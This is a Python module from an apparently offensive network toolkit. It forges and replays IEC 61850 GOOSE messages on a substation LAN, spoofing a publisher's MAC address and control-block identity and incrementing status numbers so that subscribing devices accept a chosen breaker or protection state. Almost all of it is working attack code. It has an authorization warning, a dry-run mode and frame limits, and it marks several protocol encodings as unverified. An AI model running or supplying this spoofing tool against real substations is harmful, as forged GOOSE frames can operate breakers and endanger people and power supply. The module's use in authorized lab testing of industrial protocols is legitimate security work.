"""IEC 61850 GOOSE spoofing and replay: publish forged GOOSE messages on a substation LAN.

GOOSE (Generic Object Oriented Substation Event) carries protection and control events between intelligent
electronic devices (IEDs) directly over Ethernet, EtherType 0x88B8, to a multicast address. Subscribers act on
the values they receive. GOOSE has no authentication in the standard: any host on the segment can publish a
message that claims a publisher's identity, and a subscriber that checks only the multicast address, the APPID
and the data-set references accepts it. The status number (stNum) and the sequence number (sqNum) allow a
subscriber to detect a new state and a retransmission, so a receiver that tracks them can also reject a replay.

This module sends GOOSE frames from the operator's port in two modes:

- spoof: a sequence of frames with increasing stNum (a new state each frame) and sqNum 0, carrying the
  boolean value the operator chooses. It imitates a publisher reporting a state change.
- replay: the same frame sent several times. The operator chooses the old stNum, sqNum and value; the module
  does not capture traffic, so a replay here is a re-send of a state the operator provides.

Frame layout: Ethernet II, EtherType 0x88B8, then APPID (2), Length (2, counted from APPID, the 8-octet header
included), Reserved 1 (2), Reserved 2 (2), then the APDU: a goosePDU (tag 0x61) holding the fields gocbRef (0x80),
TAtL (0x81), datSet (0x82), goID (0x83), t (0x84), stNum (0x85), sqNum (0x86), simulation (0x87), confRev (0x88)
and allData (0xAB) with one BOOLEAN entry (0x83).

Verified from sources: EtherType 0x88B8; the multicast range 01-0C-CD, with 01 as the datagram type for GOOSE;
the APPID, Length, Reserved 1 and Reserved 2 fields; the APDU field tags 0x80 to 0x87 and the lengths of
TAtL (5 in the standard table, see NOT verified), t (8 octets), and the boolean (1 octet, 0 = FALSE).

NOT verified against the standard text: the goosePDU tag (the sources retrieved disagree: 0x61 in ASN.1
application encoding, 0x81 in a published figure caption), the tags confRev (0x88) and allData (0xAB), the
encoding of the 32-bit integers (the module uses a 4-octet value with length 4; a table in the standard lists
length 5), the meaning of the Length field's start point, the quality octet of t, and the simulation bit in
Reserved 1 (the module sets only the simulation field in the APDU). The module marks them.

Intended only for networks you own or are explicitly authorized to test. A forged GOOSE can open or close a
breaker in a live substation. Run it only on a lab bus with the primary equipment disconnected.
"""

from __future__ import annotations

import struct
import threading
import time
from collections.abc import Callable
from dataclasses import dataclass, replace
from typing import Any

from scapy.all import Ether, sendp
from scapy.packet import Packet, Raw

from macabre.attacks.common import Runner, normalize_unicast_mac, read_interface_mac, run_command

ETHERTYPE_GOOSE = 0x88B8
DEFAULT_DESTINATION = "01:0c:cd:01:00:01"
MODES = ("spoof", "replay")
TAG_GOOSE_PDU = 0x61                 # NOT verified: the sources disagree (0x61 vs 0x81)
TAG_GOCB_REF = 0x80
TAG_TATL = 0x81
TAG_DATSET = 0x82
TAG_GOID = 0x83
TAG_T = 0x84
TAG_ST_NUM = 0x85
TAG_SQ_NUM = 0x86
TAG_SIMULATION = 0x87
TAG_CONF_REV = 0x88                  # NOT verified in the sources used
TAG_ALL_DATA = 0xAB                  # NOT verified in the sources used
TAG_BOOLEAN = 0x83                   # boolean entry inside allData, from the standard table
MAX_APPID = 0x3FFF
MAX_NAME_LENGTH = 64                 # operator limit, not from the standard
MAX_COUNT = 20
MIN_INTERVAL_SECONDS = 0.001
MAX_INTERVAL_SECONDS = 10.0


@dataclass(frozen=True)
class GooseConfig:
    iface: str                          # operator interface, on the substation LAN under test
    mode: str = "spoof"                 # "spoof" or "replay"
    destination: str = DEFAULT_DESTINATION  # GOOSE multicast, 01-0C-CD-01-xx-xx
    source_mac: str = ""                # Ethernet source = the publisher MAC claimed; empty = this interface's MAC
    gocb_ref: str = "MACabre/LLN0$GO$gcb01"
    dat_set: str = "MACabre/LLN0$dataset01"
    go_id: str = "MACabre-IED"
    appid: int = 0x0001                 # 0 to 0x3FFF
    tatl_ms: int = 2000                 # time allowed to live, milliseconds, 1 to 2^32 - 1
    conf_rev: int = 1                   # configuration revision, 0 to 2^32 - 1
    st_num: int = 1                     # first status number, 0 to 2^32 - 1
    sq_num: int = 0                     # sequence number, 0 to 2^32 - 1
    value: bool = True                  # the boolean value carried in allData
    simulation: bool = False            # sets the simulation field in the APDU
    count: int = 3                      # frames to send, 1 to 20
    interval: float = 0.5               # seconds between frames
    dry_run: bool = False               # build frames but do not send them

    def __post_init__(self) -> None:
        if self.mode not in MODES:
            raise ValueError("The mode must be spoof or replay.")
        if not self.destination.lower().startswith("01:0c:cd:01"):
            raise ValueError("The destination must be a GOOSE multicast address, 01:0c:cd:01:xx:xx.")
        if len(bytes.fromhex(self.destination.replace(":", ""))) != 6:
            raise ValueError("The destination must be a 6-octet MAC address.")
        if self.source_mac:
            normalize_unicast_mac(self.source_mac)
        for label, text in (("gocbRef", self.gocb_ref), ("datSet", self.dat_set), ("goID", self.go_id)):
            if not text or len(text.encode("ascii")) > MAX_NAME_LENGTH:
                raise ValueError(f"The {label} must be ASCII, 1 to {MAX_NAME_LENGTH} characters.")
        if not 0 <= self.appid <= MAX_APPID:
            raise ValueError(f"The APPID must be between 0x0000 and 0x{MAX_APPID:04x}.")
        if not 1 <= self.tatl_ms <= 0xFFFFFFFF:
            raise ValueError("The TAtL must be between 1 and 4294967295 milliseconds.")
        for label, value in (("configuration revision", self.conf_rev), ("status number", self.st_num),
                             ("sequence number", self.sq_num)):
            if not 0 <= value <= 0xFFFFFFFF:
                raise ValueError(f"The {label} must be a 32-bit value.")
        if not 1 <= self.count <= MAX_COUNT:
            raise ValueError(f"The count must be between 1 and {MAX_COUNT}.")
        if not MIN_INTERVAL_SECONDS <= self.interval <= MAX_INTERVAL_SECONDS:
            raise ValueError(
                f"The interval must be between {MIN_INTERVAL_SECONDS:g} and {MAX_INTERVAL_SECONDS:g} seconds."
            )


@dataclass
class GooseStats:
    frames: int = 0
    source_mac: str = ""
    status: str = ""


def ber_tlv(tag: int, value: bytes) -> bytes:
    """Tag, length (short form below 128 octets, long form above) and value."""
    if len(value) < 0x80:
        return bytes([tag, len(value)]) + value
    encoded = len(value).to_bytes((len(value).bit_length() + 7) // 8, "big")
    return bytes([tag, 0x80 | len(encoded)]) + encoded + value


def build_goose_apdu(config: GooseConfig, st_num: int, sq_num: int, timestamp: int) -> bytes:
    """The goosePDU with its fields in the order of the standard table."""
    t_value = struct.pack(">I", timestamp) + b"\x00\x00\x00" + b"\x0a"  # fraction and quality: NOT verified
    all_data = ber_tlv(TAG_ALL_DATA, ber_tlv(TAG_BOOLEAN, b"\xff" if config.value else b"\x00"))
    fields = (
        ber_tlv(TAG_GOCB_REF, config.gocb_ref.encode("ascii"))
        + ber_tlv(TAG_TATL, struct.pack(">I", config.tatl_ms))
        + ber_tlv(TAG_DATSET, config.dat_set.encode("ascii"))
        + ber_tlv(TAG_GOID, config.go_id.encode("ascii"))
        + ber_tlv(TAG_T, t_value)
        + ber_tlv(TAG_ST_NUM, struct.pack(">I", st_num))
        + ber_tlv(TAG_SQ_NUM, struct.pack(">I", sq_num))
        + ber_tlv(TAG_SIMULATION, b"\xff" if config.simulation else b"\x00")
        + ber_tlv(TAG_CONF_REV, struct.pack(">I", config.conf_rev))
        + all_data
    )
    return ber_tlv(TAG_GOOSE_PDU, fields)


def build_goose_payload(config: GooseConfig, st_num: int, sq_num: int, timestamp: int) -> bytes:
    """GOOSE header (APPID, Length, Reserved 1, Reserved 2) followed by the APDU.

    Length counts from APPID, the 8-octet header included (NOT verified). Reserved 1 and 2 are 0.
    """
    apdu = build_goose_apdu(config, st_num, sq_num, timestamp)
    header = struct.pack(">HHHH", config.appid, 8 + len(apdu), 0, 0)
    return header + apdu


def build_goose_frame(config: GooseConfig, source_mac: str, st_num: int, sq_num: int, timestamp: int) -> Packet:
    """Ethernet II frame with EtherType 0x88B8 and one GOOSE message."""
    return Ether(src=normalize_unicast_mac(source_mac), dst=config.destination, type=ETHERTYPE_GOOSE) / Raw(
        load=build_goose_payload(config, st_num, sq_num, timestamp)
    )


def goose_frames(config: GooseConfig, source_mac: str, timestamp: int) -> list[Packet]:
    """The frames the run sends, in order. spoof: stNum rises by one per frame and sqNum stays 0.
    replay: the same frame each time.
    """
    if config.mode == "replay":
        frame = build_goose_frame(config, source_mac, config.st_num, config.sq_num, timestamp)
        return [frame] * config.count
    return [
        build_goose_frame(config, source_mac, (config.st_num + i) & 0xFFFFFFFF, 0, timestamp)
        for i in range(config.count)
    ]


def run_goose(
    config: GooseConfig,
    stop_event: threading.Event,
    on_progress: Callable[[GooseStats], None],
    run: Runner | None = None,
    send: Callable[..., Any] | None = None,
) -> GooseStats:
    """Send `count` GOOSE frames in the chosen mode, one per interval, unless `stop_event` is set."""
    run = run or run_command
    send = send or sendp
    mac = normalize_unicast_mac(config.source_mac) if config.source_mac else read_interface_mac(config.iface, run)
    summary = (
        f"{config.count} GOOSE frame(s) in {config.mode} mode to {config.destination}, gocbRef {config.gocb_ref}, "
        f"APPID 0x{config.appid:04x}"
    )

    if config.dry_run:
        stats = GooseStats(source_mac=mac, status=f"Dry run: would send {summary}. Nothing sent.")
        on_progress(replace(stats))
        return stats

    frames = goose_frames(config, mac, int(time.time()))
    stats = GooseStats(source_mac=mac)
    for frame in frames:
        if stop_event.is_set():
            break
        send(frame, iface=config.iface, verbose=False)
        stats.frames += 1
        on_progress(replace(stats))
        stop_event.wait(config.interval)
    stats.status = (
        f"Sent {stats.frames} of {config.count} requested GOOSE frame(s) ({summary}). Check the subscribers' "
        "state and their stNum/sqNum tracking; this module does not read the replies."
    )
    on_progress(replace(stats))
    return stats
